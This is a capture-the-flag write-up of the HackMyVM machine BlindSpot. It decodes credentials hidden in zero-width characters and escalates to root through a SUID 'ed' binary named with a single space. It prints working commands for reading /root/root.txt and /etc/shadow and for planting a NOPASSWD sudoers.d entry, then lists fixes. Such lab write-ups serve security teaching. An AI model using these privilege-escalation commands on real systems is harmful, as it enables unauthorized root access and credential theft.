# BlindSpot Write-up

| Field | Value |
| --- | --- |
| Platform | HackMyVM |
| Machine | BlindSpot |
| Difficulty | Easy |
| Services | `22/tcp` OpenSSH 10.3, `80/tcp` Werkzeug 3.1.8 + Python 3.14.3 |
| Vulnerability | SUID `ed` at `/usr/bin/ ` (CWE-269, CWE-732), no CVE |
| Date | 2026-12-01 |

Port 80 serves a 616-byte page, but only 16 bytes of it are visible text. The remaining 200 characters are zero-width, and decoding them yields the string `flag{1nv151b13:invisible}`. The colon splits that string into SSH credentials: user `1nv151b13` with password `invisible`. The user flag sits in `~/user.txt`. For root, `find / -perm -4000` lists a file whose name is a single space. That file is GNU `ed` with the SUID bit set. `ed` keeps root privileges for file reads and writes even though it drops them before running a shell through `!sh`. A single `p` command is enough to read `/root/root.txt`.

This box has no CVE. Both weaknesses are configuration mistakes: a secret shipped in an HTTP response, and a SUID bit left on a text editor.

```mermaid
flowchart LR
    A["80/tcp<br/>Flask / Werkzeug"] -->|"200 zero-width chars"| B["1nv151b13 : invisible"]
    B -->|"ssh"| C["user.txt"]
    C -->|"SUID ed named space"| D["read /root/root.txt"]
    D --> E["root flag"]
```

## 1. Recon

The first command is a full TCP scan. Guessing that only 22 and 80 are open is the easiest way to miss a port:

```bash
┌──(nothspec㉿Nothspec)-[~]
└─$ nmap -sT -Pn -p- --min-rate 3000 -T4 --open 192.168.1.14
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 10.3 (protocol 2.0)
80/tcp open  http    Werkzeug/3.1.8 Python/3.14.3
```

Each flag does its own job. `-p-` scans all 65535 ports, `--open` hides the closed ones so the list stays readable, `--min-rate 3000` keeps the scan fast, and `-Pn` skips host discovery. That last flag matters on Windows: nmap prints "host seems down" even when `ping` answers, and without `-Pn` the scan returns nothing. `-sT` is there because a Windows host cannot run a SYN scan without admin rights. On Kali, `sudo nmap -sS -Pn -p- --min-rate 3000 192.168.1.14` does the same job faster.

Only two ports answer. Port 22 needs credentials we do not have yet, so the web server is the entry point. The version string says `Werkzeug/3.1.8`, which is the Flask development server. A small Flask app usually serves one or two routes, so the page itself is worth reading before any directory brute force.

## 2. The invisible flag

Start with what the page shows. `-s` silences curl's progress meter, and `head -c 60` stops after 60 bytes so the terminal does not fill with hidden characters:

```bash
┌──(nothspec㉿Nothspec)-[~]
└─$ curl -s http://192.168.1.14/ | head -c 60
Flag is not here
```

<img src="web-zero-width.png" alt="Browser at 192.168.1.14 showing only the text Flag is not here" width="100%">

The visible text is 16 bytes. Now count what the server actually sent:

```bash
┌──(nothspec㉿Nothspec)-[~]
└─$ curl -s http://192.168.1.14/ | wc -c
616
```

616 against 16 leaves a 600-byte gap. To be sure the gap is not just markup, compare it with a path that does not exist, then look at the headers:

```bash
┌──(nothspec㉿Nothspec)-[~]
└─$ curl -s http://192.168.1.14/nope | wc -c
207

┌──(nothspec㉿Nothspec)-[~]
└─$ curl -s -D - -o /dev/null http://192.168.1.14/
HTTP/1.1 200 OK
Server: Werkzeug/3.1.8 Python/3.14.3
Content-Type: text/html; charset=utf-8
Content-Length: 616
Connection: close
```

`-D -` writes the response headers to stdout and `-o /dev/null` throws the body away, so the terminal shows headers only. On a Windows host, change that last argument to `-o NUL`; curl.exe reads `/dev/null` as `D:\dev\null` and fails with a write error.

The 404 page is 207 bytes, so a plain "not found" never reaches 616. The extra bytes on `/` are characters that take up space but draw nothing: `U+200B` (zero width space) is a 0 bit, `U+200D` (zero width joiner) is a 1 bit, and 200 of them take 600 bytes in UTF-8. That works out to 25 bytes of hidden text, so this is steganography rather than encryption. No key is involved, and one loop decodes it:

```bash
┌──(nothspec㉿Nothspec)-[~]
└─$ curl -s http://192.168.1.14/ | python3 -c "import sys;d=sys.stdin.read();b=''.join('1' if c=='\u200d' else '0' for c in d if c in '\u200b\u200d');print(''.join(chr(int(b[i:i+8],2)) for i in range(0,len(b)-7,8)))"
flag{1nv151b13:invisible}
```

The Python reads the whole body, keeps only the two zero-width characters, turns `U+200D` into 1 and `U+200B` into 0, then slices the bit string into groups of eight and prints each group as a character.

This string is a hint rather than the objective. The colon splits it into the user `1nv151b13` and the password `invisible`, while the actual flag files print `--- Objective Secured ---`.

## 3. SSH as 1nv151b13

```bash
┌──(nothspec㉿Nothspec)-[~]
└─$ ssh 1nv151b13@192.168.1.14
1nv151b13@192.168.1.14's password:

1nv151b13@BlindSpot:~$ id
uid=1000(1nv151b13) gid=1000(1nv151b13) groups=1000(1nv151b13)

1nv151b13@BlindSpot:~$ ls -la ~
-rw-r--r--    1 root     1nv151b13        44 user.txt

1nv151b13@BlindSpot:~$ cat user.txt
--- Objective Secured ---
```

`id` shows a single group and no sudo group, which rules out the quick win before we even try it. `user.txt` belongs to root but is readable by the group `1nv151b13`, so the account from the web hint reads it without any privesc.

## 4. Local enumeration

The cheapest check comes first: can this account borrow root?

```bash
1nv151b13@BlindSpot:~$ echo invisible | sudo -S -l
[sudo] password for 1nv151b13: Sorry, user 1nv151b13 may not run sudo on BlindSpot.

1nv151b13@BlindSpot:~$ uname -a
Linux BlindSpot 7.0.8-0-stable #1-Alpine SMP PREEMPT_DYNAMIC 2026-05-16 x86_64 Linux
```

Alpine, and `sudo` refuses the account even when the password is supplied. Next come files we can write and binaries that carry privilege. Three candidates look promising, and all three fail:

```bash
1nv151b13@BlindSpot:~$ ls -la /opt
-rwxrwxrwx    1 root     root           403 May 17  2026 app.py

1nv151b13@BlindSpot:~$ grep command_user /etc/init.d/1nv151b13-app
command_user="1nv151b13:1nv151b13"
```

`/opt/app.py` is world-writable, but the OpenRC service starts it as `1nv151b13`. Editing the app gives code execution as the user we already are, so it is not a privesc.

```bash
1nv151b13@BlindSpot:~$ ls -la /bin/bbsuid
---s--x--x    1 root     root         14224 Jan 10  2026 /bin/bbsuid

1nv151b13@BlindSpot:~$ /bin/bbsuid --install
bbsuid: Only root can install symlinks
```

`bbsuid` is SUID root and unreadable, so it looks like a way in. It checks the real uid rather than the effective one, and the real uid is ours, so it refuses.

```bash
1nv151b13@BlindSpot:~$ getcap -r / 2>/dev/null
/usr/bin/python3.14 cap_net_bind_service=ep
```

`getcap` finds one capability, and it only allows binding a port below 1024, which the app already does.

## 5. SUID ed with a space for a name

With sudo, writable services, and capabilities all out of the picture, the next step is the setuid list:

```bash
1nv151b13@BlindSpot:~$ find / -xdev -perm -4000 -type f 2>/dev/null
/bin/umount
/bin/bbsuid
/bin/mount
/usr/bin/
/usr/bin/expiry
/usr/bin/chsh
/usr/bin/chage
/usr/bin/passwd
/usr/bin/gpasswd
/usr/bin/sudo
/usr/bin/chfn
```

`-perm -4000` means the setuid bit is set, `-type f` skips directories, `-xdev` stays on the root filesystem, and `2>/dev/null` hides the permission errors from directories we cannot read. Most of the list is what Alpine ships, so `mount`, `umount`, `passwd`, `sudo`, and friends are SUID on purpose.

The line `/usr/bin/` is the one to stop on. `find` prints each path as directory plus name, and this name is a single space, so the path appears to end at a space nobody can see. Reprint the names with escapes to make it visible:

```bash
1nv151b13@BlindSpot:~$ find / -xdev -perm -4000 -type f -print0 2>/dev/null | xargs -0 -n1 printf '%q\n' | grep 'usr/bin'
/usr/bin/\ 
/usr/bin/expiry
...
```

`-print0` separates results with NUL bytes instead of newlines, `xargs -0` reads those, and `printf '%q'` prints a shell-quoted name. The space shows up as `\ `.

The escape output only proves that the space entry exists. Python lists the directory and shows every unprintable name at once:

```bash
1nv151b13@BlindSpot:~$ /usr/bin/python3 -c "import os;print([(repr(n),oct(os.stat('/usr/bin/'+n).st_mode)) for n in os.listdir('/usr/bin') if n.strip()=='' or any(ord(x)>126 for x in n)])"
[("' '", '0o104755'), ("' \\u2063'", '0o100755')]
```

Two odd names, two different modes. The plain space is `4755`, SUID and root-owned, while the second is a space plus an invisible separator at `0755`, and it does nothing useful. That decoy is why the mode check comes before running anything. Quote the path with single quotes so the shell keeps the space:

```bash
1nv151b13@BlindSpot:~$ stat '/usr/bin/ '
File: /usr/bin/
Size: 51504       Blocks: 104        IO Block: 4096   regular file
Access: (4755/-rwsr-xr-x)  Uid: (    0/root)  Gid: (    0/root)
...
```

Next, identify the binary. It is readable, so `strings` works:

```bash
1nv151b13@BlindSpot:~$ strings '/usr/bin/ ' | grep -iE 'usage|ed is'
Usage: %s [options] [[+line] file]
Ed is the standard text editor.
```

It is GNU `ed`, the line editor. Editors are a bad fit for SUID, because their whole job is opening and writing files.

The obvious move is a shell escape, so we try that first. `printf` feeds two commands through the pipe: `!id` runs a shell command inside `ed`, and `q` quits:

```bash
1nv151b13@BlindSpot:~$ printf '!id\nq\n' | '/usr/bin/ ' 2>&1
uid=1000(1nv151b13) gid=1000(1nv151b13) groups=1000(1nv151b13)
```

It prints `uid=1000`, so `ed` drops its effective uid before forking the shell. The shell escape is a dead end on this build. File operations take another path, and there the effective uid stays 0:

```bash
1nv151b13@BlindSpot:~$ printf 'p\nq\n' | '/usr/bin/ ' /root/root.txt
44
--- Objective Secured ---
```

`ed file` prints the byte count when it opens the file, which is the `44`, and `p` prints the current line. That read is the root flag. The same trick reads `/etc/shadow`, because `ed` opens the file as root.

Writing uses the same path. In `ed`, `a` starts appending, a line of text follows, a single `.` ends the input, `w` writes, and `q` quits. `/etc/sudoers` includes `/etc/sudoers.d`, so one file there is enough:

```bash
1nv151b13@BlindSpot:~$ printf 'a\n1nv151b13 ALL=(ALL) NOPASSWD: ALL\n.\nw\nq\n' | '/usr/bin/ ' /etc/sudoers.d/99-pwn
1nv151b13@BlindSpot:~$ sudo -S id <<< invisible
uid=0(root) gid=0(root) groups=0(root),1(bin),2(daemon),3(sys),4(adm),6(disk),10(wheel),11(floppy),20(dialout),26(tape),27(video)
```

`sudo -S` reads the password from standard input, which is why the password is piped in rather than typed at a prompt. Remove `/etc/sudoers.d/99-pwn` afterwards so the box goes back to its original state.

## 6. Flags

| Flag | Path | Note |
| --- | --- | --- |
| User | `/home/1nv151b13/user.txt` | `-rw-r----- root 1nv151b13`, so the web credentials can read it |
| Root | `/root/root.txt` | readable by root only, read through the SUID `ed` |

## 7. What went wrong, and how to fix it

| # | Finding | Impact | Fix |
| --- | --- | --- | --- |
| 1 | Authentication data hidden in the page with zero-width characters | Anyone with `curl` and a five-line decoder gets the SSH password | Steganography is not access control. Never put credentials or flags in a response body |
| 2 | GNU `ed` copied to `/usr/bin/ ` with mode `4755` | Arbitrary read and write as root, including `/etc/shadow` and `/etc/sudoers.d` | `chmod u-s` the binary. No editor needs SUID |
| 3 | SUID audit left the space-named copy in place | The name hides in `ls` output and in plain `find` lines | Audit with `find -print0` plus `printf '%q'`, and compare against the package database |
| 4 | Same string is both the web flag and the SSH password | One decode step gives a working account | Separate secrets per service, and rotate them |
| 5 | `/opt/app.py` is `0777` and its service runs it | Anyone who reaches the box can change the served content | `chmod 644` and keep the app owned by root |
| 6 | `/bin/bbsuid` ships as a SUID binary with mode `0111` and a root-only installer path | Extra attack surface the box does not need | Remove custom SUID helpers, or keep them readable and audited |

So the box comes down to two small mistakes: a secret shipped inside an HTTP response, and a SUID bit left on a text editor whose name is a single space.
